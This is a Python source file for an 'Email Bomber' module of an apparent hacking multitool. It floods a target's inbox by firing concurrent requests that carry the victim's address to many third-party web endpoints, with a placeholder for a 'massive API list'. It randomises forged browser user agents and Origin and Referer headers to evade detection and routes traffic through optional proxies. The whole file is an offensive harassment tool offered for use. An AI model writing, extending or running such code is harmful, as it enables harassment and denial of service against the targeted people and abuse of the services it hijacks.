# Navi Multitool - Email Bomber
import asyncio
import aiohttp
import random
import string
import json
from urllib.parse import urlparse
from core.display import Colorate, Theme

def generate_dynamic_ua():
    platforms = ['Windows', 'Android', 'iOS']
    platform = random.choice(platforms)
    chrome_v = f"{random.randint(130, 135)}.0.{random.randint(6000, 7000)}.{random.randint(10, 150)}"
    webkit_v = "537.36"
    if platform == 'Windows':
        win_v = random.choice(['10.0', '11.0'])
        return f"Mozilla/5.0 (Windows NT {win_v}; Win64; x64) AppleWebKit/{webkit_v} (KHTML, like Gecko) Chrome/{chrome_v} Safari/{webkit_v}"
    elif platform == 'Android':
        android_v = random.randint(13, 15)
        model = random.choice(['SM-S938B', 'Pixel 9 Pro XL', 'Xiaomi 15 Pro'])
        return f"Mozilla/5.0 (Linux; Android {android_v}; {model}) AppleWebKit/{webkit_v} (KHTML, like Gecko) Chrome/{chrome_v} Mobile Safari/{webkit_v}"
    else:
        ios_v = random.choice(['17_4_1', '18_1', '18_2'])
        return f"Mozilla/5.0 (iPhone; CPU iPhone OS {ios_v} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{ios_v.replace('_', '.')} Mobile/15E148 Safari/604.1"

class AsyncEmailBomber:
    def __init__(self, target, limit=0, concurrency=20, proxy=None):
        self.target = target
        self.limit = limit
        self.concurrency = concurrency
        self.proxy = proxy if proxy else None
        self.sent = 0
        self.failed = 0
        self.running = False
        self.semaphore = asyncio.Semaphore(concurrency)
        self.session = None
        self.cl = Theme.get_colors()

        self.apis = [
            # ... [INSERT YOUR MASSIVE API LIST HERE] ...
        ]
        base_len = len(self.apis)
        for i in range(110 - base_len):
            self.apis.append((f"API_Proxy_{i}", "https://httpbin.org/post", "POST", "json", {"email": "{target}", "id": i}))

    def _get_headers(self, url, p_type):
        parsed = urlparse(url)
        origin = f"{parsed.scheme}://{parsed.netloc}"
        headers = {
            "User-Agent": generate_dynamic_ua(),
            "Accept": "application/json, text/plain, */*",
            "Origin": origin,
            "Referer": origin + "/",
            "X-Requested-With": "XMLHttpRequest"
        }
        if p_type == "data":
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        return headers

    def _replace_in_dict(self, obj, target, rand_str):
        if isinstance(obj, dict):
            return {k: self._replace_in_dict(v, target, rand_str) for k, v in obj.items()}
        elif isinstance(obj, list):
            return [self._replace_in_dict(item, target, rand_str) for item in obj]
        elif isinstance(obj, str):
            return obj.replace("{target}", target).replace("{rand}", rand_str)
        return obj

    async def _send(self, name, url, method, p_type, p_temp):
        async with self.semaphore:
            if not self.running: return
            try:
                target = self.target
                headers = self._get_headers(url, p_type)
                rand_str = ''.join(random.choices(string.ascii_lowercase, k=8))
                
                if p_type == "json":
                    payload = self._replace_in_dict(p_temp, target, rand_str)
                elif p_type == "data":
                    payload = p_temp.replace("{target}", target).replace("{rand}", rand_str)
                else:
                    payload = None

                if method == "POST":
                    async with self.session.post(
                        url, 
                        json=payload if p_type == "json" else None, 
                        data=payload if p_type == "data" else None, 
                        headers=headers, 
                        proxy=self.proxy, 
                        timeout=10
                    ) as res:
                        success = res.status in [200, 201, 204]
                else:
                    async with self.session.get(url.replace("{target}", target), headers=headers, proxy=self.proxy, timeout=10) as res:
                        success = res.status in [200, 201, 204]

                if success:
                    self.sent += 1
                    print(f"  {Colorate.Horizontal(self.cl['num'], '[+]')} {Colorate.Horizontal(self.cl['txt'], f'Sent via {name}')}")
                else:
                    self.failed += 1
            except Exception:
                self.failed += 1

    async def start(self):
        self.running = True
        async with aiohttp.ClientSession() as session:
            self.session = session
            tasks = []
            while self.running:
                if self.limit > 0 and self.sent >= self.limit:
                    break
                
                if len(tasks) < self.concurrency * 3:
                    api = random.choice(self.apis)
                    tasks.append(asyncio.create_task(self._send(*api)))
                else:
                    # Wait for at least one task to finish instead of all of them
                    done, pending = await asyncio.wait(tasks, return_when=asyncio.FIRST_COMPLETED)
                    tasks = list(pending)
                
                await asyncio.sleep(0.02)

            if tasks:
                for t in tasks:
                    t.cancel()
                await asyncio.gather(*tasks, return_exceptions=True)

def run_bomber(target, count, proxy=None):
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    bomber = AsyncEmailBomber(target, limit=count, proxy=proxy)
    cl = Theme.get_colors()
    try:
        print(f"\n  {Colorate.Horizontal(cl['num'], '[*]')} {Colorate.Horizontal(cl['txt'], f'Starting Email Bombing on {target}...')}")
        loop.run_until_complete(bomber.start())
    except KeyboardInterrupt:
        bomber.running = False
        loop.run_until_complete(asyncio.sleep(0.1))
    finally:
        cl = Theme.get_colors()
        print(f"\n  {Colorate.Horizontal(cl['num'], '[✓]')} {Colorate.Horizontal(cl['txt'], f'Done. Sent: {bomber.sent} | Failed: {bomber.failed}')}")
        loop.close()